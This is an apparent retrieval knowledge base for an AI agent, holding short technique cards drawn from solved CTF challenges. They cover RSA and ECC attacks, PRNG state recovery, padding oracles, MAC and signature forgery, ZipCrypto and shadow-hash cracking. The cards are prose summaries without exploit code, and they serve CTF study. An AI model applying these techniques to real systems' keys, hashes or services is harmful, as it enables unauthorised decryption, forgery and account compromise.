# 手法ナレッジ（MUNIN）

342 件の手法カード。METISは新しい問題の取得時にこのカードを検索し、似た問題の手法を提示します（`metis memory search`）。

## crypto

### Tiled Reed-Solomon CAPTCHA payload reassembly（成功） — [出典](ksnctf/34-are-you-human.md)

A payload can be split into fixed-size blocks, each protected with a systematic Reed-Solomon code (RS(255,64) over GF(256)), and then disguised by rendering every small raw byte chunk as a tiny distorted CAPTCHA-style tile image rather than shipping raw bytes. Recovering the payload requires: fetching all tiles (chunked HTTP Range requests when a single distribution file exceeds a tool's per-request size cap), OCR'ing each tile back to bytes, then running standard RS syndrome decoding per 255-byte codeword to correct the sparse injected noise and recover the exact original data, even though per-tile OCR itself is imperfect, as long as total errors per codeword stay under the code's correction bound.

- 適用条件: A CTF 'prove you are not a bot/OCR-resistant' or large-binary-distribution challenge where a single declared artifact exceeds the web-fetch tool's per-request byte cap, and/or where raw data is deliberately obfuscated as many small rendered image tiles; an accompanying script defining a custom finite-field/error-correcting-code scheme is the strongest signal to implement that exact decoder rather than guessing a simpler encoding.

### Point-cloud re-rendering for disputed handwritten/overlay OCR（成功） — [出典](ksnctf/34-are-you-human.md)

When reading a small, rotated, noisy rendered text overlay by eye repeatedly gives inconsistent results (ascender vs no-ascender, case ambiguity) across independent passes, stop trusting single blurry resampled image crops. Instead isolate the text's distinctive color/mask pixels, rotate the raw point coordinates analytically (not by resampling a raster), and render the result as a clean point-cloud scatter image with zero interpolation blur and no background clutter; relative glyph height/weight comparisons against unambiguous anchor letters become decisive rather than subjective.

- 適用条件: Any task requiring confident character-by-character transcription of small, rotated, or distorted rendered text (CAPTCHA-style overlays, watermarks, stylized fonts) where ordinary image crops/zooms leave case or letter-identity genuinely ambiguous and repeated guesses have failed.

### Dictionary attack across many weak-password hashes, combine by first letter（成功） — [出典](ksnctf/14-john.md)

A set of many password hashes (sha512crypt/$6$) can each individually be weak (crackable against a modest challenge-specific wordlist) while the real secret is not any single password but a combination rule across all of them (e.g. first letter of each cracked word in a fixed user order). Verifying the combination rule against an expected prefix (e.g. the platform's known flag prefix) is a strong, decisive confirmation signal before submitting.

- 適用条件: A challenge presents many shadow-style hashes plus a pointer to a challenge-specific dictionary (sometimes disguised as a fake extra hash line). sha512crypt may not be available via the host's libc (e.g. macOS); verify any from-scratch implementation against a trusted reference (openssl passwd -N) before trusting negative crack results.

### Self-referential OpenSSL passphrase-from-file: exact truncation and brute-forced unknown header bytes（成功） — [出典](ksnctf/38-canned-can-opener.md)

When a file is OpenSSL-encrypted using its own plaintext bytes as the '-pass file:' password, the usable password is only the bytes up to the FIRST of either a newline (0x0A) or an embedded NUL (0x00), not just the first line by naive newline-splitting; verify this truncation rule and the exact PBKDF2 parameters (digest, iteration count, salt location, derived-key/iv split) against the real openssl CLI on toy inputs before trusting any derived password. When the original file isn't available but a related reference file sharing the same fixed header structure is, reconstruct the password template from that reference and brute-force the few bytes that legitimately vary between the two files (e.g. an EXIF/APPn segment length field) with an in-process KDF+single-block decrypt check across the full small search space, rather than guessing a single value.

- 適用条件: A crypto/forensics challenge where a file is encrypted using a derivative of its own content as the key material, especially via a CLI tool's 'read password from file' option; applicable whenever the exact byte-level truncation/parsing convention of that option is unstated and must be empirically verified rather than assumed from documentation alone.

### shadow ハッシュの辞書攻撃（成功） — [出典](ksnctf/14-john.md)

sha512crypt を配布辞書の単語で総当たりし全アカウントを復元する。

- 適用条件: 辞書が配布され、パスワードが辞書語であること。

### 復元パスワードの頭文字連結（成功） — [出典](ksnctf/14-john.md)

復元した語列の頭文字を順に並べて隠れた文字列を得る。

- 適用条件: 先頭が既知の接頭辞 (FLAG_) になること。

### ハッシュ照合と既知プレフィックスからの鍵 (識別子) 総当たり（成功） — [出典](ksnctf/15-jewel.md)

鍵が短い数字識別子 (IMEI) 由来で、そのハッシュと一部桁が既知の場合、残り桁を列挙してハッシュ一致で鍵を復元し AES-CBC で復号する。

- 適用条件: 探索空間が 10^7 程度以下、チェックサム桁 (Luhn) で更に削減可能

### 既知の素因数によるRSA復号（成功） — [出典](ksnctf/16-math-i.md)

p,qからd=e^-1 mod phiを求めpow(c,d,n)でメッセージを得る。

- 適用条件: nの素因数が既知でeがphiと互いに素

### 厳密なべき乗の整数k乗根（成功） — [出典](ksnctf/17-math-ii.md)

大整数を二分探索でk乗根にし、再べき乗で完全一致を検証する。

- 適用条件: 法付きではなく整数として与えられた完全べき乗

### 独自GF(256)実装のReed-Solomon復号（成功） — [出典](ksnctf/34-are-you-human.md)

ソースの要素表現（バイト=指数）と符号語の並び（パリティが低次）、生成多項式の根(α^0..α^190)を読み取り、シンドローム→BM→Chien→Forneyで復号し残余シンドロームで検証する。

- 適用条件: 符号パラメータと多項式表現が配布ソースから読める。誤り数が訂正限界以内

### MT19937 状態復元による鍵ストリーム予測（成功） — [出典](ksnctf/21-perfect-cipher.md)

既知平文XORで得た連続出力を untemper して624語で状態復元し、後続の鍵ストリームを生成して別ファイルを復号する。

- 適用条件: 同一MTインスタンスの出力が連続して鍵に使われ、連続624ワード分の平文が既知であること。

### 状態誤差の逆算補正（成功） — [出典](ksnctf/21-perfect-cipher.md)

既知平文が一部不正確でも、後続平文の既知領域(零パディング等)での誤差パターンからMT漸化式を逆に辿って状態誤差を復元する。

- 適用条件: 後続ストリームに既知(零など)の領域が十分あり、誤差が疎であること。

### ROT13の識別と復号（成功） — [出典](ksnctf/2-easy-cipher.md)

文中の 'EBG KVVV' など頻出語のROT13像から換字式シーザー暗号を推定し復号

- 適用条件: 英文らしい換字暗号文

### 視覚暗号シェアの XOR 合成（成功） — [出典](ksnctf/28-lo-tech-cipher.md)

複数の2値画像を画素ごとに XOR/AND して隠し画像を復元。途中結果の文字ヒントで不足シェアを推定する。

- 適用条件: 同サイズの白黒ノイズ画像が複数ある

### RSA共通素因数(gcd)による複数証明書の鍵復元（成功） — [出典](ksnctf/33-https-is-secure.md)

複数のRSA公開鍵の法同士のgcdを取り、1より大きければ共通素因数から双方の秘密鍵を計算する。

- 適用条件: 同一素数を共有する2つ以上のRSA公開鍵が入手できる

### ZipCrypto 既知平文攻撃(Biham-Kocher)（成功） — [出典](ksnctf/19-zip-de-kure.md)

連続12バイト以上の既知平文から内部鍵3個を復元し、パスワードなしで同一パスワードの全エントリを復号する。

- 適用条件: 従来型ZipCrypto、既知平文12バイト以上(うち連続8以上)

### Shared-prime RSA factoring by GCD（成功） — [出典](alpacahack-daily/shared-prime-shared-prime.md)

If two RSA moduli share a prime factor, gcd(n1,n2) recovers it instantly; divide out to get the other factors and decrypt.

- 適用条件: Two moduli generated with a common prime.

### Continued-fraction recovery of near-shared RSA primes（成功） — [出典](alpacahack-daily/almost-share-almost-shared-prime.md)

Given n1=p*q1 and n2=(p+2)*q2 with small q1,q2, the ratio n2/n1 = (q2/q1)*(1+2/p) differs from q2/q1 by ~2/p, far below 1/(2*q1^2). By Legendre's theorem q2/q1 (lowest terms) is a convergent of the continued fraction of n2/n1; the convergent whose denominator divides n1 and has the right bit-length yields q1, hence p.

- 適用条件: Two RSA moduli sharing a prime up to a small known additive shift, with the co-factors much smaller than the shared prime.

### Pollard p-1 with a disclosed smooth structure (per-candidate split)（成功） — [出典](alpacahack-daily/yell-yell.md)

When p-1 and q-1 are products of KNOWN small primes (disclosed by the challenge) times a tiny cofactor, a plain Pollard p-1 over all of them yields gcd=n (both sides smooth). Split instead: for each disclosed prime x compute gcd(2^(E/x)-1, n) with E=lcm(1..B)*prod(primes); if x divides only p-1 the gcd reveals one factor.

- 適用条件: RSA where the prime factors of p-1/q-1 are leaked (e.g. printed) and shared across both primes.

### Recover two values from their power sums (p1,p2)（成功） — [出典](alpacahack-daily/sigma-secret-secret-sigma.md)

Given s1=x+y and s2=x^2+y^2, xy=(s1^2-s2)/2, so x,y are the roots of t^2 - s1 t + xy = 0; pick the root in the expected range. Used to invert a per-block 'sum of k-th powers' encoding.

- 適用条件: An encoding that leaks symmetric power sums of a small number of unknowns per block.

### Franklin-Reiter related-message attack（成功） — [出典](alpacahack-daily/bitflip-rsa-bitflip-rsa.md)

同一の n,e で線形関係 (m と a*m+b) にある2平文の暗号文があれば、x^e-c1 と (ax+b)^e-c2 の多項式GCDを mod n で取ると一次式になり平文が復元できる。e が小さい(~101程度まで)場合に実用的。

- 適用条件: 同一モジュラス・同一小さい指数、平文間に既知の線形関係(ビット反転 ~m = -m-1 など)。

### Recover cyclically shared near-prime factors via sqrt of modulus ratio（成功） — [出典](alpacahack-daily/neighborhood-neighborhood_distance.md)

When moduli are n1=p*q', n2=q*r', n3=r*p' with x' a small distance from x, n1*n3/n2 is approximately p^2 with relative error about 2^-(bits-16). Integer sqrt gives p within a small window; scan the window for a divisor of n1, then repeat cyclically for q and r.

- 適用条件: Several RSA moduli built from a cycle of primes where each co-factor is next_prime of another prime (small gap), so the ratio approximation error is much smaller than the prime size.

### CTR counter wraparound to reuse a forbidden keystream（成功） — [出典](alpacahack-daily/settable-counter.md)

When a CTR service forbids re-using the counter values used for a secret only by a lower-bound check, set the counter to the maximum value of the counter field so it overflows back to zero; encrypting known zeros then yields the secret's keystream (skip the blocks before the wrap).

- 適用条件: Settable CTR initial counter, counter field narrower than the block (e.g. 8-byte nonce + 8-byte counter), library allows wrap except back to its own initial value (pycryptodome).

### 小さい素因数を持つ RSA 法の Pollard rho による分解（成功） — [出典](alpacahack-daily/small-n.md)

素因数の一方が数十 bit 程度と小さい RSA の n を Pollard rho で分解し、phi から秘密指数を求めて復号する。計算量は小さい方の素因数の平方根程度。

- 適用条件: RSA の公開値 n, e, c が与えられ、n の素因数のどれかが小さい（目安 64 bit 以下）か、n 全体の bit 長が通常より短いとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 共通法 RSA 攻撃（gcd(e1,e2)>1 の場合を含む）（成功） — [出典](alpacahack-daily/reused-n.md)

同じ平文を同じ法 n と異なる公開指数で暗号化した暗号文の組から、拡張ユークリッドの係数を指数にして m^g（g=gcd(e1,e2)）を復元する。g>1 でも m^g<n なら整数の g 乗根で平文を得られる。

- 適用条件: 同じ n、同じ平文に対して異なる e で作った暗号文が2つ以上あり、gcd(e1,e2) が 1 か、平文が十分短い小さな値であるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 一次因子の積で作られた多項式の有理根による復元（成功） — [出典](alpacahack-daily/equation-cipher.md)

秘密の値を一次因子 (a_i*x - b_i) の積として埋め込んだ多項式から、既知の分母候補ごとに整数化した式で有理根 b_i/a_i を判定して値を復元する。復元後は多項式を作り直して係数の完全一致を確認する。

- 適用条件: 多項式の整数係数が与えられ、各根の分母（素数の列など）が推定でき、分子が印字可能文字などの小さい範囲にあるとき。約分で値が等しくなる場合があるため、最後に再構成して検証する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 連分数による小さい秘密指数の復元（Wiener attack）（成功） — [出典](alpacahack-daily/small-d.md)

e/n を連分数展開し、各 convergent k/d について phi=(ed-1)/k から p+q を求め、二次方程式の判別式が完全平方数になるかで正しい d を見分ける。

- 適用条件: RSA の秘密指数 d が n^(1/4) 程度以下と小さいとき。e が n とほぼ同じ bit 長であることが手がかりになる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### gcd(e, φ)>1 の RSA 型暗号での g 乗根列挙による復号（成功） — [出典](alpacahack-daily/even-worse-rsa.md)

e と φ が互いに素でないとき、e/g の逆元で m^g を求める。そのあと有限体上の多項式 x^g - y を Cantor-Zassenhaus 等で分解して g 個の根を列挙し、平文の形式から正しいものを選ぶ。

- 適用条件: φ（素数法なら p-1）が計算でき、g=gcd(e,φ) が小さく、平文の形式（接頭辞など）で候補を見分けられるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### p+q の漏洩からの RSA 素因数分解（成功） — [出典](alpacahack-daily/i-cannot-decrypt-rsa.md)

n と p+q（または (p±1)(q±1) のように n と p+q で表せる値）が分かれば、t^2-(p+q)t+n=0 を解いて p, q を求められる。

- 適用条件: n とともに p+q を含む対称式（誤った φ 計算の結果など）が公開されているとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 誤った秘密指数で変換された RSA 出力の逆冪による復元（成功） — [出典](alpacahack-daily/i-cannot-decrypt-rsa.md)

誤った φ から作った d で復号した値は m^(e*d) mod n になる。素因数分解して真の φ を得たうえで e*d と φ が互いに素なら、逆指数を掛けて元の平文に戻せる。

- 適用条件: 誤った鍵で冪乗した結果と n の素因数分解（または真の φ）が得られ、指数と真の φ の gcd が 1（または小さい）であるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### RSA 乗法準同型を使った復号オラクルのブラインディング回避（成功） — [出典](alpacahack-daily/decrypt-shop.md)

textbook RSA の復号オラクルが標的暗号文との完全一致だけを拒否する場合、c*r^e mod n を送って m*r mod n を受け取り、r の逆元を掛けて平文を得る。

- 適用条件: パディングのない RSA の復号オラクルがあり、拒否条件が暗号文の値の一致だけで、n と e が分かるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### mod 2^n 多項式系のビット単位リフト（成功） — [出典](alpacahack-daily/super-simultaneous-equations-super_simultaneous_equations.md)

mod 2 の解から始めて1ビットずつ上位へ拡張し、全式を満たす候補だけ保持するDFS/BFS。

- 適用条件: 式数が未知数より多く、候補が爆発しない過剰決定系
- 根拠: official verdict: correct (verified solve recorded in the source run)

### チェーンXORの先頭鍵総当たり（成功） — [出典](alpacahack-daily/you-are-my-friend.md)

各バイトが前の平文とXORされる方式は、先頭の鍵1バイトを総当たりし既知プレフィックスで判定する。

- 適用条件: 鍵空間が小さく、既知のフラグ接頭辞がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 複数の非単射変換の観測を交差させる位置別総当たり（成功） — [出典](alpacahack-daily/multi-xor.md)

バイト独立な変換と既知鍵なら各バイト256候補を全試行し、複数の暗号文の一致で絞る。

- 適用条件: 状態がバイト単位で独立、ラウンド鍵が既知
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ECB 暗号化 BMP の可視化と幅推定（成功） — [出典](alpacahack-daily/aes-is-dead.md)

最頻暗号文ブロックを背景とみなして白黒マップ化し、ブロック列の自己相関が最大となる stride から画像幅を復元して文字を読む。

- 適用条件: ECB で暗号化された単純な背景を持つ非圧縮画像で、ヘッダサイズが既知
- 根拠: official verdict: correct (verified solve recorded in the source run)

### XOR+置換SPN のアフィン性を利用した1クエリ復号（成功） — [出典](alpacahack-daily/the-horn.md)

E(x)=L(x) xor c の形なら E(0) で c を取り、L の逆で復号できる。

- 適用条件: 非線形層が無く、鍵加算とビット/バイト置換のみ。選択平文オラクルがある。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Repeated AND-mask sampling then OR（成功） — [出典](alpacahack-daily/wither.md)

ランダムマスクとの AND 出力を多数回集めて OR すると平文が復元できる。

- 適用条件: マスクが毎回独立で、同一平文を何度も暗号化できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Commitment collision via omitted field（成功） — [出典](alpacahack-daily/fake-shuffle-proof.md)

ハッシュ対象から属性が欠落している場合、別入力に対し同じ proof を再利用する。

- 適用条件: issue 側の入力制約が verify 側より厳しく、欠落属性が制約対象
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 全入力列挙による判別テーブル（成功） — [出典](alpacahack-daily/camelid-match.md)

秘密ビットと乱数シフトの全組み合わせを列挙し、出力から秘密関数値が一意に決まるかを確認してテーブル化する。

- 適用条件: 乱数空間が小さく出力が観測可能
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 周期平文をずらしたブロックで1バイトずつ復元（成功） — [出典](alpacahack-daily/aesaesaesaesaesaes.md)

周期とブロック長が互いに素だと全オフセットのブロックが現れ、既知接頭辞を1バイトずつ伸ばせる。

- 適用条件: 平文が既知接頭辞付きの繰り返し
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 和を OR/XOR から復元する恒等式（成功） — [出典](alpacahack-daily/flag-is-a-plus-b-flag-is-a-b.md)

A+B=(A|B)+(A&B) と A&B=(A|B)-(A^B) より A+B=2(A|B)-(A^B)。

- 適用条件: A|B と A^B が既知で A+B が目的値であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 線形ヒントからの RSA 素因数復元（成功） — [出典](alpacahack-daily/lazy-rsa.md)

a*p+b*q が既知なら、和 hint と積 ab*n から二次方程式を解いて p,q を得る。

- 適用条件: n=pq と、既知係数 a,b による p,q の線形結合が公開されているとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ECDSA signature malleability (r, n-s)（成功） — [出典](alpacahack-daily/one-more-approval.md)

既存の有効署名(r,s)から(r,n-s)を作ると同じ鍵・メッセージで有効な別署名になる。

- 適用条件: 検証側がlow-s正規化をせず、署名のバイト列一致で再利用を判定している。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Poly1305 の既知 r から s を復元して偽造（成功） — [出典](alpacahack-daily/lets-poly1305-let-s-poly1305.md)

r が既知なら poly 評価値を自前計算し、観測した tag から s を引き算で求めて任意メッセージの tag を生成する。

- 適用条件: r が漏洩し s が固定で、tag を1回取得できる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Poly1305 single-block key recovery with known s（成功） — [出典](alpacahack-daily/lets-poly1305-2-let-s-poly1305-2.md)

sが既知のとき、1ブロックのメッセージのタグからaccを復元し、r=acc/c mod pをclamp条件でフィルタして一意に決める。

- 適用条件: sが既知、任意メッセージ1回のタグが得られ、r再利用で別メッセージのタグが要求される。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### bcrypt 72-byte truncation signature forgery（成功） — [出典](alpacahack-daily/biribiri.md)

bcrypt を署名/MACとして秘密+メッセージに使うと72B以降が無視されるため、先頭72B以降を改変して署名を再利用できる。

- 適用条件: 秘密長が既知で、メッセージ先頭 (72-秘密長) バイトを保てば残りを改変可能な構造。bcrypt 4.x など切り詰める実装。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Lagrange interpolation at x=0 for Shamir shares（成功） — [出典](alpacahack-daily/3-pieces.md)

しきい値以上のシェアから素体上でラグランジュ補間し f(0) を復元する。

- 適用条件: 素数modの多項式、シェア数>=しきい値、x座標が既知で異なる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 小さい公開指数 RSA の整数 e 乗根（成功） — [出典](alpacahack-daily/small-e.md)

パディング無しで m^e < n のとき、暗号文の整数 e 乗根が平文になる。

- 適用条件: e が小さく平文が短い(m^e<n)、パディング無し。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### GF(2) 行列累乗で xorshift を超長ステップ進める（成功） — [出典](alpacahack-daily/xorshift521.md)

shift/XOR のみの RNG は GF(2) 線形写像なので、行列化して位数で指数を縮約し二乗法で累乗する。

- 適用条件: 遷移関数が線形で、状態ビット数程度の行列が扱え、周期(位数)の約数が分かる/検証できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Hasse区間BSGSで点位数を求めてPohlig-Hellman（成功） — [出典](alpacahack-daily/elliptic-equation.md)

小さい素数体上の曲線で、Hasse区間をBSGSで探索し点の位数の倍数を得て素因数分解、滑らかならPohlig-HellmanでDLPを解く。

- 適用条件: 体が約64bit以下で位数が小さな素因数の積。sage/PARI無しでも可。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### DH small subgroup confinement（成功） — [出典](alpacahack-daily/a-piece-of-dhke.md)

p-1 に小さい因数 r がある時、位数 r の元を公開値として送ると共有鍵が r 通りに限定され、総当たりで鍵を特定できる。

- 適用条件: サーバが相手の公開値を部分群/位数検証せず、秘密指数で冪乗した結果から鍵を導出する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Affine cipher break via E(0) and public linear map（成功） — [出典](alpacahack-daily/honk-the-klaxon.md)

暗号がXORと公開の線形層のみならE(x)=Ax^bとなる。E(0)でbを取り、Aを公開構造から計算して逆変換する。

- 適用条件: 鍵が加算(XOR)のみで混合され、拡散層がGF(2)線形かつ可逆。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ROT13 decoding with explicit output formatting and JSON verdict checks（未確定）
<!-- munin:78b005c5862f1fc1 -->

Decode a thirteen-letter alphabet substitution, read the resulting instructions, and apply only the specified output formatting. Inspect the official submission JavaScript and require a strict boolean success response from its official endpoint. Static success dialogs in an HTML source are not verdicts. The external official response confirmed acceptance; native controller integration remains unassessed because the JSON protocol is unsupported.

- 適用条件: Readable text results from ROT13 and specifies output formatting; a public official JavaScript client defines the JSON submission and verdict contract.

### Z/nZ[i] 上の RSA で位数 p±1 を使った復号（成功） — [出典](alpacahack-daily-b-side-2026-11/rsangle.md)
<!-- munin:7ebf5c748a615ab3 -->

Z/nZ[i] で暗号化する RSA 変種では、素因数ごとに p≡3 mod 4 なら位数 p+1 系、p≡1 mod 4 なら p-1 系で e の逆元を取り、CRT で戻す。ノルム 1 の元ならそれぞれ p+1・p-1 の部分群に入る。

- 適用条件: n を素因数分解できること（小さい n など）と、e が対応する群位数と互いに素であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### CBC 復号後に RSA をかけるオラクルでの n 復元と Franklin-Reiter（成功） — [出典](alpacahack-daily-b-side-2026-11/broken-ares.md)
<!-- munin:3d7d1463bf99a0bb -->

同じ暗号文ブロックを IV=そのブロックで繰り返すと平文が繰り返しになり、出力が乗法的に関係するので gcd で隠された n が分かる。IV のビット反転で既知の差を持つ二平文を作れば、Franklin-Reiter（多項式 gcd）で平文が戻る。

- 適用条件: IV と暗号文長を自由に選べる復号オラクルで、復号結果に公開指数の RSA がかかること。平文の先頭バイト（フラグ形式）が分かっていること。e=65537 なら half-gcd 実装が必要。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 同じ秘密に別の乱数を掛けた出力の gcd で秘密を取り出す（成功） — [出典](alpacahack-daily-2026-02/substance.md)
<!-- munin:cfbd475e62c2fb10 -->

m*r と m*s が分かれば gcd は m に小さな因数が付いた値になる。残りの小さな因数は総当たりで外せる。

- 適用条件: 同じ平文に小さな乱数を掛けた値が複数出力される
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 小さな素数の剰余を CRT で結合して秘密を復元する（成功） — [出典](alpacahack-daily-2026-02/rre-time-limiter-rre_time_limiter.md)
<!-- munin:702c3ddb4bb39c07 -->

法の積が秘密より大きければ、余りの組から秘密が一意に決まる。

- 適用条件: flag % p が多数の互いに素な p について与えられる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 乱数を使い回した Paillier 暗号文の比から平文の差を読む（成功） — [出典](alpacahack-daily-2026-02/alpaillier.md)
<!-- munin:7d6f45da87024208 -->

g=n+1 のとき (1+n)^d = 1+nd mod n^2 となる。同じ r^n なら暗号文の比から平文の差が分かる。

- 適用条件: Paillier で r（r^n）がループの外で一度だけ作られている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### p の上位ビットが分かる RSA を Coppersmith 法で解く（成功） — [出典](alpacahack-daily-2026-02/copper-copper-copper-coppercoppercopper.md)
<!-- munin:3307720007ecce0e -->

未知の下位ビットが N^(1/4) 未満なら f(x)=pbar+x の小さな根が求まり、p が分かる。

- 適用条件: p の上位ビットが漏れており、未知部分が N の 1/4 乗より小さい
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ECB の選択平文で全候補の暗号文の表を作る（成功） — [出典](alpacahack-daily-2026-02/aaaaaaaaeeeeeeeessssssss.md)
<!-- munin:14dc9543c052787d -->

ECB は同じ平文ブロックが同じ暗号文になる。候補ブロックをすべて暗号化させれば、対象ブロックを表引きで復号できる。

- 適用条件: 同じ鍵で任意の平文を暗号化でき、秘密が少ない候補のブロックに分かれる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 1 バイトだけのパディングオラクルで各ブロックの最終バイトを復元する（成功） — [出典](alpacahack-daily-2026-02/one-byte-padding-oracle-attack.md)
<!-- munin:1e41c07a2c55460f -->

直前の暗号文ブロックの最終バイトを総当たりし、パディングが 0x01 として通る値から平文の最終バイトが分かる。

- 適用条件: CBC の復号でパディングの正否が分かり、各ブロックの未知部分が 1 バイト
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Carry-free limb convolution to polynomial factorization（成功） — [出典](alpacahack-daily-b-side-remaining/complete-rsa.md)
<!-- munin:78b7058da88ce395 -->

疎な基数表現を持つ因数の積を、桁上がりのない係数畳み込みとして整数係数多項式へ持ち上げ、因数分解して元の整数因数を復元する。

- 適用条件: 各因数の limb 幅と個数から、すべての畳み込み係数が基数未満であり桁上がりしないと証明できること。
- 根拠: 8個の192 bit limb の積和は387 bit未満で基数2^512未満。復元した2因数について積が公開 n と一致した。

### 固定長の CRC 原像を GF(2) の連立一次方程式で作る（成功） — [出典](alpacahack-b-side/crc-256.md)
<!-- munin:aee59ddf03a4bb8f -->

長さを固定すると CRC は入力ビットのアフィン関数になる。1 ビットだけ違う 2 文字を各位置の選択肢にすれば、文字種の制約を守ったまま線形代数で目標値に合わせられる。

- 適用条件: CRC（多項式は任意、256 ビットでもよい）の値を一致させる入力を作らせ、文字種と長さだけが制約されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### S-box の衝突による等値類で AES のラウンド鍵バイトを特定する（成功） — [出典](alpacahack-b-side/hennessy.md)
<!-- munin:d61d457d81adada5 -->

S-box が全単射でないと、入力 x^k が衝突する 2 つの x は同じ出力になる。応答の等値類を公開写像の等値類と比べれば k が決まる。

- 適用条件: S-box（または逆 S-box）が公開されたランダム写像で、1 バイトだけ変えた問い合わせを何度も送れる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 多項式の有限差分の gcd で伏せられた法を復元する（成功） — [出典](alpacahack-b-side/missing-piece.md)
<!-- munin:db129db14b463ae7 -->

次数 d の多項式の値の d+1 階差分は 0 になる。法が伏せられていれば差分は法の倍数なので、複数の差分の gcd で法が求まる。

- 適用条件: 等間隔の x で多項式の値が mod P で与えられ、P が公開されていない
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 低密度ナップサックを格子基底縮約（LLL/BKZ）で解く（成功） — [出典](alpacahack-b-side/iwashi.md)
<!-- munin:3d7a0ae2574ffb1b -->

重みが大きく要素数に対して密度が低い部分和問題は、CJLOSS 型の格子の最短ベクトルに 0/1 解が現れる。小数の重みは一定倍して整数化すればよい。

- 適用条件: 部分和の目標値と重みが公開され、重みのビット長が要素数より十分大きい
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 4p-1 = DV^2 の素因数を CM 曲線で分解する（Cheng の 4p-1 法）（成功） — [出典](alpacahack-b-side/life-is-probably-full-of-bugs.md)
<!-- munin:747470cc43de56db -->

4p = 1 + D·V^2 なら、判別式 -D の CM 曲線のどれかの位数が p になる。mod n で [n]P を計算すると、逆元が取れない箇所で p が現れる。

- 適用条件: RSA の素数生成が p = (D·V^2+1)/4 のような特殊形をしている（D は 3 など小さい）
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Boneh-Durfee で d < n^0.292 の RSA を破る（成功） — [出典](alpacahack-b-side/re-small-d.md)
<!-- munin:6c492989d81364d4 -->

ed = 1 + k(n+1-(p+q)) を mod e の 2 変数多項式とみなし、小さい根 (k, -(p+q)) を格子で求める。パラメータ m, t を上げると上限に近づく。

- 適用条件: d が n^0.25 より大きく n^0.292 より小さい（Wiener 攻撃では解けない）
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 既知の線形変換を含む小さい e の RSA を Coppersmith で解く（成功） — [出典](alpacahack-b-side/re-small-e.md)
<!-- munin:1f527645a9a654a6 -->

m = A·x + B（A, B は既知）なら (A·x+B)^e - c の小さい根を求めればよい。根の上限は n^(1/e)。既知の接頭辞と接尾辞を外すと未知部分が小さくなる。

- 適用条件: e が小さく、平文が既知の定数と未知の短い秘密の線形結合になっている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### MT19937 の状態を逆算して過去の出力を求める（成功） — [出典](alpacahack-b-side/the-past-or-the-future.md)
<!-- munin:c65721b19a4db3b8 -->

twist の式は x[n] の上位 1 ビットと x[n+1] の下位 31 ビットだけを使う。連続する出力から 2 本の式を立てれば、見えていない過去の状態語も復元できる。

- 適用条件: 連続する 624 個の 32 ビット出力が得られ、それより前の出力を問われる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### twist の整合性で MT19937 の出力列を見分ける（成功） — [出典](alpacahack-b-side/is-this-twisted.md)
<!-- munin:a0a2a2a5cfe85bb5 -->

MT19937 の連続出力は状態語の間に twist の線形関係を持つ。untemper した値でその関係を 1 本確かめれば、真の乱数列とほぼ確実に区別できる。

- 適用条件: 624 個以上の 32 ビット値の並びが MT19937 由来かどうかを判定させる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### nonce を使い回した Poly1305 で r を求めてタグを偽造する（成功） — [出典](alpacahack-b-side/lets-polypoly-let-s-polypoly.md)
<!-- munin:ede9eca8b02140b2 -->

鍵と nonce が同じなら s は共通なので、2 つのタグの差は r の 1 次式になる。clamp の固定ビットで繰り上がりの候補を絞れる。

- 適用条件: 同じ鍵と nonce で、選んだメッセージのタグを 2 回以上得られる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 鍵なしで h=1 グリーンリスト透かしをバイグラム統計から推定する（成功） — [出典](mod-u25-2026/11-これ誰書いたん.md)
<!-- munin:8188023bc269c566 -->

透かし付きサンプルのバイグラム頻度を、再現したベースモデルの期待頻度と比べ、(prev,next) ごとのグリーン確率を推定する。それを使って各対象文の対数尤度比を計算し、透かしの有無を二値分類する。

- 適用条件: ベースモデルの分布を再現でき、透かしのコンテキスト長が短く、透かし付きサンプルが十分にあるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### デバッグログの比較値の長さから MAC の切り詰め比較を見抜く（成功） — [出典](mod-u25-2026/19-通ってしまった指示.md)
<!-- munin:d2d511988b45f416 -->

